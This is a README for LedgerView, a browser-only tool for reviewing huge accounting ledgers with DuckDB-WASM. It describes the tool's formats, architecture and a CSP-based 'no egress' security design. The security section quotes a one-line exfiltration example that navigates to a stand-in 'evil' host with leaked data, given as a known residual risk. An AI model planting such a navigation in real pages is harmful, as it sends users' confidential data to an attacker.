<p align="center">
  <img src="public/favicon.svg" width="76" alt="LedgerView logo" />
</p>

<h1 align="center">LedgerView</h1>

<p align="center"><b><i>Accountant made their accounting tools</i></b></p>
<p align="center">Browse, filter and export huge ledgers right in your browser — 100% local, nothing uploaded.</p>

<p align="center">
  <img src="https://img.shields.io/badge/version-0.8.0-FD5108" alt="version" />
  <a href="LICENSE"><img src="https://img.shields.io/badge/License-MIT-yellow.svg" alt="License: MIT" /></a>
  <img src="https://img.shields.io/badge/DuckDB--WASM-OLAP-FFF000?logo=duckdb&logoColor=black" alt="DuckDB-WASM" />
  <img src="https://img.shields.io/badge/React-18-61DAFB?logo=react&logoColor=black" alt="React" />
  <img src="https://img.shields.io/badge/TypeScript-5-3178C6?logo=typescript&logoColor=white" alt="TypeScript" />
  <img src="https://img.shields.io/badge/Vite-6-646CFF?logo=vite&logoColor=white" alt="Vite" />
</p>

<p align="center">
  <a href="https://ledgerview.pages.dev"><img src="https://img.shields.io/badge/▶_Live_Demo-ledgerview.pages.dev-FD5108" alt="Live Demo" /></a>
</p>

<p align="center">
  <b>English</b> | <a href="README.zh-TW.md">繁體中文</a>
</p>

---

**LedgerView** is a web app for reviewing very large general/detail ledgers (明細帳)
entirely in the browser. It runs an analytical database (DuckDB) in WebAssembly, so
filtering, sorting and scrolling through hundreds of thousands — or millions — of rows
stays smooth. Filter down to what you need, then **copy or export to Excel in one click**
to build your working papers. **Every file stays on your machine**: nothing is uploaded to
any server, and the whole app can be hosted as a plain static site.

▶ **Try it:** https://ledgerview.pages.dev

---

## 💡 Why LedgerView

When an accounting firm reviews a client's ledger, the file routinely runs to hundreds
of thousands or millions of rows. **Excel often can't open it, or grinds to a halt** —
filtering and scrolling become unusable.

Three needs drove this tool:

- **Speed at scale.** Reviewers need to filter, sort and scroll a million-row ledger
  fluidly, plus quick subtotals/averages on a selected numeric column (a common audit
  task) — without exporting to yet another system.
- **Client data must never leave the machine.** For an accounting firm, confidentiality
  is non-negotiable. LedgerView runs **100% in the front end** — no upload, no backend —
  and goes further by **enforcing no outbound connections at the code level** (see the
  **🔒 Security — no egress** section below), so even a compromised page can't exfiltrate data.
- **Working papers in one step.** Reviewing a ledger usually means keeping the filtered
  subset as a working paper. Once you've filtered and sorted down to what you need,
  LedgerView lets you **copy it in one click** (paste straight into Excel) or **export to
  Excel / CSV / Parquet**. You can also save the current filter + sort as a reusable
  **snapshot** — so the tedious select-copy-paste cleanup is gone.

It's built by an accountant, for the accounting workflow — hence the slogan,
*"Accountant made their accounting tools."*

---

## 🔧 How it works

| Layer | Technology | Role |
|---|---|---|
| Query engine | [DuckDB-WASM](https://github.com/duckdb/duckdb-wasm) | In-browser OLAP database. CSV is materialized; Parquet is queried in place (streaming). |
| Persistence | OPFS (Origin Private File System) | `opfs://` database file; auto-degrades to memory mode when unsupported. |
| Grid | [AG Grid Community](https://www.ag-grid.com/) (MIT) | Infinite Row Model: scroll/sort/filter are translated into DuckDB SQL. |
| Excel parsing | [SheetJS](https://sheetjs.com/) | Parses XLSX/XLS in a Web Worker, converts to Arrow IPC, then imports into DuckDB. |
| Front end | React + Vite + TypeScript | Pure static bundle. |

### Formats, handling & size limits

| Format | How it's handled | Suggested limit | Persistence |
|---|---|---|---|
| **CSV** (UTF-8) | `CREATE TABLE AS read_csv` (materialized) | 1 GB | ✅ saved |
| **XLSX / XLS** | Parsed by SheetJS in a Web Worker → imported | 100 MB | ✅ saved |
| **Parquet** | `CREATE VIEW … read_parquet` (**in-place / streaming**, not materialized) | 10 GB | ✅ disk mode: copied into OPFS & saved; memory mode: session-only |

- Exceeding the suggested limit shows a soft warning (you can continue).
- **Non-UTF-8 CSV (e.g. Big5) is not supported** — you'll be prompted to "re-save as CSV UTF-8". **JSON is not supported.**

### Data flow

```
React UI + AG Grid (Infinite Row Model)
      │  getRows(sort/filter) → SQL builder (parameterized, strictly escaped)
      ▼
DuckDB-WASM worker ── opfs://ledgerview.db (or :memory:)
      ▲
SheetJS parse worker (XLSX/XLS → chunked Arrow IPC) ── insertArrowFromIPCStream
```

- Each imported source = one DuckDB **relation**, switched via tabs:
  - CSV/XLSX → a **base table** (materialized, has `rowid`, persisted).
  - Parquet → a **VIEW over `read_parquet`** (in-place, **no `rowid`**, session-only).
- Filter/sort state is compiled by `src/lib/sql/` into
  `SELECT … WHERE … ORDER BY … LIMIT … OFFSET …`. Column names come only from
  `DESCRIBE` and are strictly quoted; all filter values are whitelist-escaped — closing
  off SQL injection.
- A snapshot is `CREATE TABLE snap_… AS SELECT …` — **always materialized into a base
  table and stored in OPFS** (even when the source is a streaming Parquet VIEW; this is
  the persistence exit for session-only Parquet).

### 🔒 Security — no egress

Beyond "the code doesn't call out", the project **blocks outbound connections at the
code level** so that even an injected payload (XSS / supply-chain) can't ship data out:

- **Double-layer CSP:** the HTTP header in `public/_headers` (primary, incl.
  `frame-ancestors`) plus a `<meta http-equiv="Content-Security-Policy">` fallback in
  `index.html`.
- The core is **`connect-src 'self' blob: data:`** — only same-origin and local
  blob/data, **no external sources** → `fetch`/XHR/WebSocket/`sendBeacon` can't reach the
  network. `img-src`/`font-src`/`style-src` (no external) close off `<img>`, external
  fonts and CSS `@import` exfiltration paths too.
- All runtime requests are **same-origin** (self-hosted `duckdb *.wasm.gz` and the
  self-hosted Parquet extension). No CDN, analytics or telemetry; DuckDB
  auto-install/auto-load is disabled.
- **Residual risk (known):** CSP can't stop top-level navigation
  (`window.location = 'https://evil/?leak=…'`). To close that, harden at the
  browser/environment layer (e.g. Chrome `URLBlocklist`/`URLAllowlist`) or deploy
  air-gapped — LedgerView runs fully offline.

### 📦 Deployment & packaging

- `dist/` is a pure static bundle — host it anywhere. Uses the non-COI DuckDB bundle, so
  **no COOP/COEP headers needed**; must run in a **secure context** (HTTPS or localhost)
  for OPFS.
- **DuckDB wasm vs Cloudflare Pages' 25 MiB limit:** DuckDB's wasm (~33–38 MiB) exceeds
  the cap, so the build **gzips it** (`scripts/prepare-duckdb-wasm.mjs` →
  `public/duckdb/*.wasm.gz`, ~7–9 MiB) and `gunzipToWasmBlobUrl()` in
  `src/lib/duckdb/db.ts` decompresses at runtime (with a `maybeGunzip` magic-byte check so
  dev servers that transparently un-gzip still work).
- **Self-hosted Parquet extension:** the project vendors the DuckDB Parquet extension
  (`scripts/prepare-duckdb-extensions.mjs`) and points `custom_extension_repository` at
  the same origin — so Parquet opens fully offline / on an intranet, with no outbound call.

---

## 📊 Test results

<p align="center">
  <img src="docs/demo-9gb-parquet.gif" alt="Scrolling and filtering an 800-million-row, 9 GB Parquet file in LedgerView" />
</p>

**A 9 GB Parquet file with 800,000,000 rows (8 columns) opens, scrolls and filters
smoothly — entirely in the browser**, in disk mode (an in-place streaming query over OPFS),
with no server involved.

| Scenario | Format | Rows | File size | Columns | Result |
|---|---|---|---|---|---|
| Large ledger | Parquet | 800,000,000 | 9 GB | 8 | Smooth scrolling & filtering (in-place streaming query) |

---

## 🗂️ Code architecture

```
src/
├─ components/        UI by area
│  ├─ layout/         AppShell (top bar, tabs, status bar, language toggle)
│  ├─ grid/           AG Grid wrapper, column defs, datasource, filters/, cell menu
│  ├─ snapshots/      Snapshot side panel
│  ├─ import/         XLSX import wizard
│  └─ common/         Toasts, activity overlay, changelog modal, icons
├─ store/             Zustand stores (datasets, snapshots, ui)
├─ hooks/             useImportManager (import queue & wizard orchestration)
├─ lib/
│  ├─ duckdb/         DB init, query queue, activity, schema
│  ├─ sql/            SQL builder: filter-model, sort-model, ident/literal escaping
│  ├─ importers/      detect, csv, parquet, orchestrator + xlsx/ (Web Worker)
│  ├─ exporters/      clipboard, xlsx, duckdb COPY (csv/parquet), zip, download
│  ├─ opfs/           OPFS files & quota
│  ├─ snapshots/      snapshot create/list/delete service
│  ├─ datasets/       dataset register/restore service
│  └─ ui/             deterministic task progress
├─ i18n/              English + Traditional Chinese locales, reactive switcher
└─ types/             dataset / filters / snapshot types
```

- **Relation model:** CSV/XLSX become base tables (materialized, persisted); Parquet is a
  streaming VIEW (session-only). Snapshots are always materialized base tables in OPFS.
- **Huge Parquet:** the in-browser DuckDB is 32-bit (4 GB ceiling). For files with very
  large row groups, pre-split them on the desktop first:
  `npm run repartition -- <input.parquet> [outDir] --rows-per-group 100000 --file-size 512MB`,
  then open the smaller files.
- Detailed design decisions and rationale: [`docs/DECISIONS.md`](docs/DECISIONS.md).

---

## ⚠️ Known limitations

- **Target browsers are Chrome / Edge.** OPFS persistence is incomplete on Firefox/Safari;
  the app auto-degrades to a "memory mode (not saved)" badge and data is lost when the tab
  closes.
- **OPFS is single-writer:** opening a second LedgerView tab can't take the lock and that
  tab falls back to memory mode.
- **Memory ceiling:** WASM is 32-bit (4 GB linear memory). CSV is materialized (≤ 1 GB in
  practice); Parquet streams and can open files far larger than memory (≤ 10 GB), but a
  **single query** (large sort, high-cardinality DISTINCT) is still bounded by 4 GB. Export
  and copy have size guards that steer you to download when too large.
- **CSV is UTF-8 only** (non-UTF-8 like Big5 is blocked with a re-save prompt); **JSON is
  not supported.**
- **SheetJS version:** the build environment blocks the SheetJS CDN, so this project uses
  the last npm release `xlsx@0.18.5`. It still reads XLSX/XLS in dense mode but lacks later
  CDN-only security fixes. Parsing runs on user-owned files inside an isolated Web Worker,
  limiting risk; if your environment can reach `cdn.sheetjs.com`, prefer
  `npm i https://cdn.sheetjs.com/xlsx-0.20.3/xlsx-0.20.3.tgz`.

---

## 📄 Disclaimer

This software is provided **"as is"**, without warranty of any kind, express or implied.
You are solely responsible for verifying results (data accuracy, exports, browser
compatibility, etc.). **Use at your own risk.**

---

<p align="center">
  <sub>LedgerView v0.8.0 · <a href="LICENSE">MIT License</a></sub>
</p>
